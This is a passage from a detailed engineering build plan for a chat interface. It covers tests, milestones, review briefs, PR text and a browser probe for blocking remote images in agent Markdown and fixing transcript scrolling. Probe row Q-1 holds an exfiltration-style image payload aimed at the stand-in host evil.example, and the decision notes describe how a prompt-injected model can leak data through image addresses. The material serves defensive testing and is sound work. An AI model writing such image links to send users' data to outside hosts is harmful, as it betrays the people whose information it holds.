- Rows 22 and 23 also turn the `a2ui` pin red, so judge them by C-2 alone.
- Removing the `typeof ResizeObserver` guard has no row. It would turn T-4 and every other mounted test of PT red.
- Raw HTML (M-3) has no row, because the rule belongs to react-markdown and no line here sets it.
- The guard `if (words.trim())` has no row. Without it a run of blank lines would add only an empty box of no height. C-3 asserts that no such box stands between its two cards.

The campaign runs once, on the reviewed tree. Its baseline is the six test files of section 4: TA-1, TA-2, TB-1, TB-2, `a2ui` and `bf664`. Record the base tree and the sha256 of AM, IX, IS, WT, WP, AV and PT. If BF-1141 is dropped, leave out rows 24 to 27 and 29 to 33. If the slice is dropped, leave out rows 19 to 23 and the C and W cases.

## 7. Milestones

Two Builder delegations: M1 with M2, then M3 to M6. About 50 tool calls each are expected; stop and report at 150. Apply blocks byte for byte. No `git stash`. Stage by path; never `git add -A`.

| Run | Files |
|---|---|
| A (1) | `ui/src/components/ui/__tests__/AgentMarkdown.bf1140` |
| B (1) | `ui/src/__tests__/safeMarkdown.surfaces.bf1140` |
| C (12) | in `ui/src/__tests__/`: `ArtifactDrawer.` `markdown-render`, `docx-pdf`, `list-render`, `copy-button`, `version-selector`; `WardRoomPostItem`, `WardRoomDmSync`, `WardRoomThreadDetail.attach`, `WardRoomThreadDetail.shareScreen`, `Pwa`; in `ui/src/components/wardroom/__tests__/`: `WardRoomPosts.crewScope.f266`, `WardRoomThreadDetail.bf812` |
| D (4) | in `ui/src/__tests__/`: `IntentSurface.refusalNotAgentTurn`, `IntentSurface.audioRender`, `BuildReview.bf978`, `BuildQueueApprove.bf937` |
| E (9) | `ProfileChatTab.safeText.ad1202`, `WardRoomReplies.safeText.ad1202`; in `ui/src/components/profile/__tests__/`: `ProfileChatTab.` `a2ui`, `metadata`, `threadTranscript`, `ad1075`, `ad984b`, `bf664`; `ChatMessageRow` |
| F (11) | in `ui/src/components/profile/__tests__/`: `ProfileChatTab.` `openMicSend.bf1135`, `groupReplyIdentity`, `bf718`, `bf720`, `bf764`, `crewSession`, `crewScope.f9`, `crewScope.f264`, `groupsend`; in `ui/src/__tests__/`: `ProfileChatTab.test.tsx`, `ProfileChatTabVoice` |

Each run is guarded: one worker, a 1,024 MB cap and about 290 s. C is the largest by file count. The peaks on the base are 412 MB (C), 467 MB (D), 548 MB (E without its two new files) and 472 MB (F). A, B and E with its new files are not measured: split a run that nears the cap. `ConsultedEvidence.test.tsx`, `IntentSurface.bf812.test.tsx` and `BridgeFaults.test.tsx` are not run focused. The whole suite covers them and the other `IntentSurface` files.

**Base counts**

Tests, time and peak were measured on the base tree on 2026-12-26, 14:39 to 14:41Z, on an idle host, each run through the guarded wrapper. All passed. That capture held no console output, so the act lines were measured later the same day, on a clean copy of the same `ui/` tree, through the wrapper with `--reporter=verbose`: the `not wrapped in act` lines of each run's stderr, counted by file under its `stderr | <file>` headers. The test counts were the same.

| Run | Files | Tests | act lines | Time | Peak |
|---|---|---|---|---|---|
| C | 12 | 74 | 1 | 31.5 s | 412 MB |
| D | 4 | 54 | 236 | 15.8 s | 467 MB |
| E without its two new files | 7 | 140 | 1 | 19.1 s | 548 MB |
| F | 11 | 208 | 27 | 37.2 s | 472 MB |

Per file, where known:

| File | Tests | Source |
|---|---|---|
| `openMicSend.bf1135`, `crewScope.f9`, `ProfileChatTabVoice`, `crewScope.f264`, `groupsend` | 55, 15, 10, 10, 12 | BF-1137's Build notes, its final files |
| `bf664`, `a2ui`, `WardRoomPostItem`, `ArtifactDrawer.markdown-render` | 11, 14, 7, 1 | counted by reading |
| all others | not measured | the run totals above are the oracle |

Act lines per file on the base. Every other file of Runs C to F reads 0.

| Run | File | act lines |
|---|---|---|
| C | `ArtifactDrawer.version-selector` | 1 |
| D | `BuildQueueApprove.bf937` | 20 |
| D | `BuildReview.bf978` | 216 |
| E | `bf664` | 1 |
| F | `ProfileChatTabVoice` | 3 |
| F | `crewScope.f264` | 1 |
| F | `crewSession` | 23 |

BF-1137's Build notes counted 3 act lines for `ProfileChatTabVoice` and 1 for `crewScope.f264`, and both figures were right.

| Step | Do | Oracle |
|---|---|---|
| Base | the orchestrator, before any change: Runs C, D, E (without its two new files) and F. Done on 2026-12-26 | all pass: C 74, D 54, E 140, F 208; `not wrapped in act` lines: C 1, D 236, E 1, F 27 |
| M1 | the Builder reproduces Run C's base, then adds TA-1 and TA-2; Runs A and B | C: 74 pass. A: the file does not load (`AgentMarkdown` cannot be resolved). B: 3 of 3 fail, each at the `<img>` count |
| M2 | A-1 to A-8; Runs A to D | all pass: A 30, B 3, C 74, D 54; act lines C 1, D 236 |
| Review 1, commit 1 | a fresh `Diff Reviewer` (`gpt-6.1-sol`, read-only) on BF-1140; the orchestrator commits it | |
| M3 | TB-1 to TB-3; Run E | 147 run. 7 fail: C-1, C-3 (at `Before`, after its premises), C-4, C-5, W-1 (both) and the `a2ui` pin. The other 140 pass, C-2 among them |
| M4 | B-1 to B-6; Runs C, E and F | all pass: C 74, E 147, F 208 |
| Review 2, commit 2 | the same for the slice | |
| M5 | TC-1; Run E | 154 run. 6 fail: T-1, T-2, T-3, T-5, T-6 (at its last assertion) and T-7. The other 148 pass, T-4 among them |
| M6 | C-1 of section 3 (PT, four pairs); Runs E and F | all pass: E 154 (`bf664` 18), F 208 |
| M5 and M6 again, from revision 3 to revision 4 | the changes of TC-1 on revision 3's PT, `bf664` alone; then those of C-1, Runs E and F | first 18 run and 2 fail: T-6 at its first assertion, T-7 at its last. Then as M6 |
| Review 3, commit 3 | the same for BF-1141 | |
| Host free | the orchestrator: `npx tsc -b`, the whole UI suite, the campaign, the probe | exit 0; section 12's counts; 33 rows killed; section 12's rows |
| M7 | the documents, after merging `origin/main`; commit 4 | the ledger check exits 0 |

While the host is shared, the Builder runs one guarded Vitest process at a time, and M1 to M6 need nothing else. `npx tsc -b` runs before commit 1 if the host allows it, and before the push in any case.

If a case is red or green against this table, stop and report the first failing assertion. Do not change an assertion to fit. If `npx tsc -b` rejects a type in AM, report the message: the plugin and `components` types were read, not compiled.

**`not wrapped in act` lines.** The change adds no state and no asynchronous step, so no change is expected in an existing file. The base reads 1 in Run C, 236 in Run D, 1 in Run E without its two new files, and 27 in Run F, by file as in the table above. Revision 1's BF-1140 candidate read the same in Runs C and D. Run with `--reporter=verbose` and count stderr by its `stderr | <file>` headers; a log without console output proves nothing. After each milestone a file's count must equal its base count, and a different count is a finding. At risk are the files that mount the crew room and send: `ProfileChatTabVoice`, `crewScope.f264`, `openMicSend.bf1135`, `groupsend`, and in the whole suite `bf292`, `bf293` and `bf918`, which have no base count here, so measure them on the base tree before you compare. The new test files and T-1 to T-7 have no base either: report their lines. Where a count differs, run that file three times on each tree and report all the counts with the finding. Silence nothing.

## 8. What does not change

- `ChatMessageRow.tsx`, its `pre-wrap` bubble, the approval and evidence rows below it.
- The Captain's rows and system rows in crew rooms, and his rows in the main chat.
- Card detection, the cards, and what a card click sends.
- The stored text and the history in a request body. Speech gets the text the base hands it: the reply after `stripMarkdownForSpeech`.
- When and how the transcript scrolls to a new message.
- The plain previews of section 5, `EntryReader`, image and DOCX artifacts.
- The vessel, its routes and headers, and the desktop app.

## 9. Follow-ups (not here)

- The desktop window sets no content policy for the vessel's page (P2, desktop).
- The HXI document has no Content-Security-Policy header (P2, the vessel).
- The desktop window has no handler for a new-tab link; not measured (P3).
- `ArtifactViewer.tsx` loads a remote image for `text/uri-list`, and possibly inside converted DOCX HTML, which is unverified (P3).
- Plain previews show Markdown marks (P4).
- The transcript does not follow content that grows without a new message (P4, by reading).
- The following can end when the box shrinks just after he scrolls to the end himself, or as a smooth scroll ends (P4, by reading; section 2's Limits).
- F332, F278, F279, F371, F372 and F373 stay as filed.

## 10. Review brief

Verify these properties, and class each finding as ordinary reach or injected-only.

**BF-1140**

1. Rendered by the component, no Markdown gives an `<img>` or another element that loads by itself. (Image and link-list artifacts are files, not Markdown: section 9.)
2. The link that stands for an image carries the image's address, or there is no link when the address is refused. No link is inside a link.
3. Raw HTML is shown as text, whole.
4. The Captain's text in the main chat is not rendered.
5. A mounted instance whose props do not change does not parse its text again. A new mount does.
6. The comments and section 2's Limits say what the code does.
7. In a message a single line break is one break, also in the words of an image, inside a link or not. In a document it flows. The Limits name the one exception.

**The slice**

1. Only rows with role `agent` are rendered in crew rooms, in 1:1 chats, rooms and calls alike.
2. Each stub line that is a card today is a card after, in the same place, with the same click.
3. No nonblank content is lost between, before or after cards, and its order is kept: each nonblank line goes to a card or to the component. What Markdown itself does not show is in the Limits.
4. Stored text, request history and the text handed to speech are as on the base.

**BF-1141**

1. Only a view that was at its end is moved, within today's 80 px. It is moved also when the scroll event of our own instant move arrives after the box has changed again. The Limits name the events that are not covered.
2. Each shown transcript box has one live observer, and a hidden or closed one has none.
3. On the page the observer writes only `scrollTop`, so it cannot change the box it watches. The position `goToEnd` keeps is a ref, which draws nothing.
4. A scroll event is taken as our own move's only when it is the first one after the move and carries the position the move reached. It then leaves the pin alone. Every other event is judged as on the base, with the box as it is.

## 11. Tracking

- **Build notes:** append to this prompt.
- **DECISIONS.md:** DC-1 with BF-1140, DC-2 with the slice, DC-3 with BF-1141, each with the build's date. Leave out the entry of a part that is dropped.

**DC-1** (M7)

```
<<<<<<< SEARCH
## Era V — Civilization (Phases 31-36)
=======
## Era V — Civilization (Phases 31-36)

### BF-1140 -- an agent's Markdown loads nothing by itself (2026-12-26, #2034 F370)
- **The rule.** One shared component (`ui/src/components/ui/AgentMarkdown.tsx`) renders an agent's Markdown. An image becomes a link with its alt text, links open in a new tab, a refused address leaves its text alone, and raw HTML stays text.
- **Why.** A model can be led to write an address that carries what it knows, and a browser asks for an image as soon as it is shown. A click is the Captain's decision.
- **Host names too.** The page asks the browser not to look up the hosts of its links before a click.
- **Line breaks.** A message keeps a single line break; an artifact is a document, where it flows.
- **Rejected.** An allowlist of image hosts; `rehype-raw`; a new dependency for line breaks.
>>>>>>> REPLACE
```

**DC-2** (M7, after DC-1)

```
<<<<<<< SEARCH
- **Rejected.** An allowlist of image hosts; `rehype-raw`; a new dependency for line breaks.
=======
- **Rejected.** An allowlist of image hosts; `rehype-raw`; a new dependency for line breaks.
- **Whose text (AD-1202's safe rich content slice, #1142, F3).** In crew rooms and quarters an agent's rows are rendered, while the Captain's and system rows stay as written. In the Ward Room every post is rendered, his included, as a thread's first post already was. The lines between cards are rendered; the cards are found line by line, as before.
>>>>>>> REPLACE
```

**DC-3** (M7, after DC-1)

```
<<<<<<< SEARCH
### BF-1140 -- an agent's Markdown loads nothing by itself (2026-12-26, #2034 F370)
=======
### BF-1141 -- the transcript stays at its end when the chat gets shorter (2026-12-26, #2034 F360)
- **The rule.** When the transcript's box changes size, a view that was at its end goes to the new end, and a view the Captain has scrolled up is left alone.
- **A late scroll event.** A browser can deliver the scroll event of our own move after the box has changed again. That event is recognised by the position the move reached and does not end the following. Every other event is judged by the box as it is, so a scroll of the Captain's is never read as ours because of an older size.
- **Why the box.** Lines and strips above and below the chat come and go. Watching the box covers them all; naming each one would miss the next.

### BF-1140 -- an agent's Markdown loads nothing by itself (2026-12-26, #2034 F370)
>>>>>>> REPLACE
```

- **PROGRESS.md:** one top entry directly under `# ProbOS Progress`, in the form of the entries there (Cause, Change, Tests, Reach, Remaining, Contract), with the measured numbers.
  - Heading: `**BF-1140, BF-1141 and AD-1202's safe rich content slice (<date>), #2034 and #1142 -- the text of crew replies is safe and formatted.**` It must not hold the word `open` in its first 120 characters.
  - Reach: ordinary for the formatting, the Ward Room's line breaks, the links and F360. F370 needs a model to write the image.
- `scripts/gen_ad_ledger.py` without `--online`, then with `--check`, which must exit 0. Read the ledger's diff: AD-1202 must not become shipped or retired by this entry. If it does, stop and report.
- The roadmap gets no row.

## 12. PR text and checks

- One pull request, one gate. Title: `HXI: crew replies are formatted and load no remote image, and the chat stays at its end when it gets shorter`. It has 108 characters and holds no `AD-` or `BF-` number, no `#` number and no word that closes an issue. The body ends with `Refs #1142 and #2034` and has no closing line. Before the merge, `scripts/nightly_status.py --check-merge`.
- Commit messages:
  1. `BF-1140: an agent's Markdown loads no remote image and its links open in a new tab (#2034)`
  2. `AD-1202 safe rich content slice: crew replies and Ward Room replies are formatted (#1142, #2034)`
  3. `BF-1141: the transcript stays at its end when the chat gets shorter (#2034)`
- The body says:
  - The Captain rebuilds `ui/dist` (`cd ui; npm run build`, then Ctrl+Shift+R). No vessel restart.
  - An image in an agent's Markdown is a link now. It loads nothing until he clicks it.
  - Crew replies show bold, lists and code. His own messages show what he typed.
  - Ward Room replies keep their lines and lists.
  - The newest words stay in view when a line or strip makes the chat shorter, unless he has scrolled up.
- `npx tsc -b`, and the whole UI suite on the candidate. Against the base (592 files, 7,223 passed, 1 skipped, BF-1137's final files): **596 files, 7,270 passed, 1 skipped**, if main adds none. Every `IntentSurface` file must be among those that ran.

**Orchestrator, in Chromium, before the pull request.** The lab tree made equal to the candidate and proved by hash, then the same probe on the base. Reuse the BF-1137 probe: its fixtures, the held chat POST, `treeIdentity` and the hygiene check. The tree identity also takes the digests of AM, IX, IS, WT, WP and AV. The probe is reviewed before it runs.

Projects: `d1280` (1280 x 800, `/#desktop`), `c480` (480 x 760) and `m390` (390 x 844, touch). The main chat, the Ward Room and the drawer are mounted by the full app (`App.tsx:131, 138`), so their rows run at `d1280` only.

Its author adds a route for `https://evil.example/**` on the browser context, not on the page, so that it covers a page a click opens. It is added after the isolation, because the last route added is tried first. It records each request (its URL, its time and `isNavigationRequest()`) and answers with a 1 x 1 PNG. The isolation counts each such answer as an escape, on every page of the context (`ui/e2e/_helpers.ts:315-327`), so the probe's hygiene check has one rule for this host:

- **On the base** its requests are expected, and the check lists them.
- **On the candidate** each request to the host is a hygiene failure, with one exception: the first navigation of the page that Q-5 opens on purpose. Q-5 exempts that one request, and only after it has asserted that the host had no request before the click, that the request is a navigation, and that its URL equals the link's `href`. Any further request to the host fails Q-5 too.

| Row | Do | Candidate must show | Base must show |
|---|---|---|---|
| Q-1 | show a message with `![chart](https://evil.example/p.png?d=<surface>)` on five surfaces: main chat, a thread's first post, a thread's reply, a Markdown artifact, a crew room (this one at all three sizes) | 0 requests to that host 3 s after the text is visible; a link `chart` | at least 1 request each for the main chat, the first post and the artifact; 0 for the reply and the crew room, with the text as typed |
| Q-2 | crew room, all sizes: a one-line reply; then one reply with a bold sentence, two lines in one paragraph, a three-item list and a code block with a 300-character line | see the numbers below | the text as typed |
| Q-3 | a Ward Room reply with the same text, `d1280` | the same numbers, except the bubble's | one run of text with no line break |
| Q-4 | crew room, all sizes, 30 messages, at the end: send a message, wait until its scroll has settled, then abort the held POST so that the red line appears; then the same after scrolling up by 300 px | at the end: distance at most 1 px; scrolled up: `scrollTop` within 1 px of its value before the line | at the end: a distance equal to the box's loss of height, within 1 px, and at least 20 px |
| Q-5 | show Q-1's message in the crew room, wait 3 s, then click its link, `d1280` | 0 requests to the host before the click; then one new page, whose first navigation goes to the link's `href`, and no other request to the host; the HXI's own address unchanged | no link |
| Q-6 (control) | type a plain message and answer it normally, all sizes | one reply, an empty and enabled composer | the same |

If the BF-1133 probe's strip steps still run at `c480` and `m390`, repeat Q-4 with them: the four-row strip, LISTENING, and the refusal. The base's distances there are 69, 116 and 167 px at 390 and 70, 107 and 158 px at 480.

Q-4 makes one change at a time. For two changes close together, run the minimal page of section 15 with the logic of C-1, before commit 3. A scroll of the Captain's is a plain write of `scrollTop` that C-1's helper does not make.
- The view is at its end, and the box shrinks from 600 to 429 px, then to 333 px in a task before the next frame: the final distance is at most 1 px.
- The view is 150 px above its end in a box of 333 px, and the box grows to 429 px and shrinks back: `scrollTop` does not change.
- The view is at the end of a box of 429 px. In one task the box shrinks to 333 px and he scrolls to 1517, 150 px above the end: `scrollTop` stays 1517. With revision 3's logic it goes to 1667.
- The view is at the end of a box of 333 px. In one task the box grows to 600 px, our jump goes to the end, and the box shrinks to 429 px: the final distance is at most 1 px. With revision 3's logic it is 171 px.
- The view is at the end of a box of 600 px and our move is made twice, so the second one gives no event. He scrolls to 800, then back to 1400, and the box shrinks to 429 px: the final distance is at most 1 px.
- The first and the fourth again at a device scale of 1.25, with heights of 600.4, 429.4 and 333.6 px: the same.

If the first or the fourth fails at either scale, the event does not carry the position the move reached. Stop: BF-1141 leaves this batch.

**Numbers for Q-2 and Q-3**

| Measure | Threshold |
|---|---|
| gap between two neighbouring blocks | 8 px, within 1 |
| height of the one-line reply's bubble (Q-2) | the base's, within 1 px |
| the two lines of one paragraph | different tops, one line height apart, within 1 px |
| left edge of a list item, from the text's left edge | at least 20 px |
| `scrollWidth` of the transcript, of the thread's scroll area and of the document | at most `clientWidth` + 1 |
| the code block | `scrollWidth` above `clientWidth`, and its box inside the bubble (Q-3: inside the post) |

**Premises first,** each checked before the page is judged:
- Q-1, Q-5: the message's plain words are visible, and the image route is installed on the context before the page loads.
- Q-2, Q-3: the words of each block are visible.
- Q-4: the transcript overflows (`scrollHeight` at least 300 px above `clientHeight`), the starting distance is at most 1 px at the end or at least 300 px when scrolled up, and the box's height fell when the line appeared.

What an outcome means:
- **A premise fails:** the row says nothing about the product. Investigate the fixture and the probe, then run the row again.
- **Q-1, or Q-5 before its click, a request on the candidate:** the egress remains. Stop; nothing ships.
- **Q-5 after its click, no new page, another address, a second request to the host, or a changed address of the HXI:** the link does not do what rule 3 of BF-1140 says. Record it and stop.
- **Q-1, no request on the base:** the control is broken, so the candidate's zero proves nothing.
- **A gap of 16 px or more in Q-2:** the bubble's `pre-wrap` reaches the text. Bring it to the Architect.
- **An overflow, or a code box outside its bubble:** a layout defect. Bring it to the Architect.
- **Q-4, a distance above 1 px at the end:** the observer did not fire, or the view was not marked as at its end. Record both and stop.
- **Q-4, `scrollTop` moved when scrolled up:** a regression. Stop.
- **Q-6 fails on the candidate and passes on the base:** a regression. Stop.

**The Captain**

1. Ask a crew member for a short list with a bold heading: you see it formatted, and your own message as you typed it.
2. Ask for an image from a web address: you see a link with its description, and a click opens it in a new tab.
3. Look at a Ward Room thread whose replies have several lines: they keep their lines.
4. At the end of a long chat, start a Conversation-mode turn or drag the call divider: the newest words stay in view. Scroll up first: the view stays where you put it.

The probe does not exercise the desktop window, a host lookup, a real model's reply or a real microphone. The Captain's checks are not measured in a browser.

## 13. Acceptance criteria

1. Every case of section 4 behaves as its table says, on the base and on the candidate.
2. All 33 mutation rows are killed.
3. `npx tsc -b` exits 0, the whole UI suite passes with the counts of section 12, and the broad gate is green on the pushed tree.
4. The probe's six rows pass at their sizes, with their premises, and Q-1's base shows its requests.
5. No file outside section 0's list changes, apart from the tests and documents named here.
6. Every departure from a block is in the Build notes with its reason.
7. Verify all changes comply with the Engineering Principles in `.github/copilot-instructions.md`.

## 14. Prior Art and Blind Spots

**Internal.** AD-1202 slice 1 named this slice and its row (UX-06, F3). AD-1074b set the rule that converted HTML is sanitized before it is shown. BF-1136 frames fetched web text for the model; this change bounds what a misled model can do to the browser. AD-984c, AD-1075 and BF-664 decided when the transcript scrolls; BF-1141 adds the box and keeps those rules. It changes how a scroll event is judged only for the event of our own instant move.

**External**

| Idea | Decision |
|---|---|
| Images in Markdown as an exfiltration path in chat clients ([collected cases](https://simonwillison.net/tags/markdown-exfiltration), [description](https://archestra.ai/blog/data-exfiltration-via-markdown-image)) | adopted: block when the text is rendered |
| Images only from allowed hosts | rejected: no need for inline images was found |
| Stripping images on the server | rejected: the stored text would no longer be what the agent wrote |
| Chromium looks up the hosts of links on `http` pages; a page can opt out ([design page](https://www.chromium.org/developers/design-documents/dns-prefetching/)) | adopted as one line. The page is old and current code was not checked |

`docs/research/reference-projects.md` was searched for chat and Markdown renderers and lists none by those terms. A review of its overdue rows (judged on 2026-12-26) is considered, deferred.

**Blind spots**

- An agent can still write a link whose address carries data. A click sends it, and the page shows only the link's words.
- jsdom sees neither spacing nor requests, so those rest on the probe.
- Opening a long chat, or showing its transcript again, parses the replies among up to 200 old messages: one parse for each run of lines, so one for a reply without cards and several for a reply with text around its cards. The cost is not measured.

## 15. Verified Against Codebase (2026-12-26, tree `30ef06548`)

| Claim | Where |
|---|---|
| the three uses | IS:5, 1178-1195; WT:2, 313-315; AV:15, 218-224 |
| react-markdown turns raw HTML into text and passes six protocols and addresses without one | `react-markdown/lib/index.js:124, 360-368, 421-440` (10.1.0, read in the lab tree) |
| `Components` and `Options` are exported | `react-markdown/index.d.ts:2, 5` |
| only two handlers make an `img` | `mdast-util-to-hast/lib/handlers/image.js:32`, `image-reference.js:36` |
| a link reference is resolved from the same definitions | `link-reference.js:22-29` |
| a hard break is a `<br>` followed by a line feed | `break.js:21` |
| an image's alt text keeps a plain line break and drops a hard one | `mdast-util-from-markdown/lib/index.js:91, 113-114, 669-682, 804-817`; `mdast-util-to-string/lib/index.js:52-72` |
| a line feed left in a text makes no `<br>` | `mdast-util-to-hast/lib/handlers/text.js:19-23` |
| the text of a code block that is not empty ends with a line feed, and an empty block has no text; a code span holds none | `code.js:18`; `inline-code.js:19` |
| a definition line is not shown | `mdast-util-to-hast/lib/handlers/index.js:61` |
| the page's reset | IX:14 |
| `font.mono` | `ui/src/components/ui/tokens.ts:22-25` |
| the body renderer, its stub order and its call | PT:262-340, 286, 318, 2912 |
| roles are `user`, `agent` and `system` | `ui/src/store/types.ts:480`; `profileTranscript.ts:30` |
| the bubble | `ChatMessageRow.tsx:93-116` |
| the post body and its mounts | WP:107-109, 118; WT:341, 344 |
| the scroll state, effect and handler | PT:1596-1662, 2872-2891 |
| the 80 px tolerance | `ui/src/chat/scrollAnchor.ts:21, 26-35` |
| a scroll event can arrive after the box has shrunk and before its observer runs | the orchestrator's minimal page in Chromium 148.0.7778.96, 2026-12-26: a box of 2,000 px of content shrinks from 600 to 429 px and, in a task after the observer's write, to 333 px. The scroll event comes next (`scrollTop` 1571, 96 px short) and the observer last. With the flag alone the view stays 96 px short |
| two tests read PT's scroll lines as source text, and none reads its refs or its scroll handler | `ProfileChatTab.ad1075.test.tsx:15`; `ProfileChatTab.threadTranscript.test.tsx:578` |
| only `ProfileChatTab.bf664.test.tsx` fires a scroll event | `fireEvent.scroll` at line 251 on the base; TC-1 adds two |
| the guard for a missing `ResizeObserver` is used elsewhere | `KnowledgeGraphView.tsx:143`; `ThreadSidebar.tsx:529` |
| a stub replaces the whole source span | `src/probos/cognitive/dm/artifact_extractor.py:661, 759-765` |
| the ported pin | `ProfileChatTab.a2ui.test.tsx:88-93` |
| IX is already read raw by a test | `ui/src/__tests__/Pwa.test.tsx:13` |
| speech gets the reply through `stripMarkdownForSpeech`, which removes the marks | PT:2492-2499; `ui/src/audio/voice.ts:1407-1418` |
| a card that is loading holds the test id of a card that is ready | `A2UIChoiceCard.tsx:64-80, 84`; `ArtifactCard.tsx:80-88` |
| what the cards need to be ready | `ui/src/components/artifacts/artifactApi.ts:30-58, 74-142`; `ui/src/components/a2ui/a2uiApi.ts:51-68` |
| a click on a card selects the artifact, or sends the pick | `ArtifactCard.tsx:73-78`; `A2UIChoiceCard.tsx:104-108`; PT:2322-2353 |
| type checks are strict, and a comparison with a literal narrows a `string` to it (mutation rows 3 and 7) | `ui/tsconfig.json:14`; `typescript/lib/typescript.js:74544, 75555-75556` (5.9.3) |
| the slice's name | `prompts/ad-1202-s1a-hxi-primitives-and-bridge-shell.md:786`; `docs/development/hxi-spatial-collaboration-program.md:314` |

### Absence Verified

- **No fourth use of `react-markdown`.** RUN: the pattern of section 5 over `ui`, without `node_modules` and `dist`. FOUND: the three imports and uses, `package.json`, the lock file and comments. HOLDS.
- **`remark-gfm` and `remark-breaks` are not installed.** RUN: Glob for both in the lab's `ui/node_modules`. FOUND: neither. HOLDS.
- **PT has no `ResizeObserver` and no `[showTranscript]` list today.** RUN: Grep for both. FOUND: none. HOLDS, so rows 26 and 27 have one place each after C-1.
- **No other production mount of `ChatMessageRow` and no other call of `renderMessageBodyWithArtifacts`.** RUN: Grep over `ui/src`. FOUND: PT:2901 and PT:2912, and tests. HOLDS.
- **The desktop app has no new-tab handler and no header rule.** RUN: Grep `setWindowOpenHandler|web-contents-created|will-navigate|onHeadersReceived` over `desktop/src`. FOUND: none. HOLDS.
- **No unmerged work on these files.** RUN: `git log --all --not HEAD --since=2026-12-20` over PT, IS, `components/wardroom`, AV and `ChatMessageRow.tsx`. FOUND: none. HOLDS for local and fetched refs.
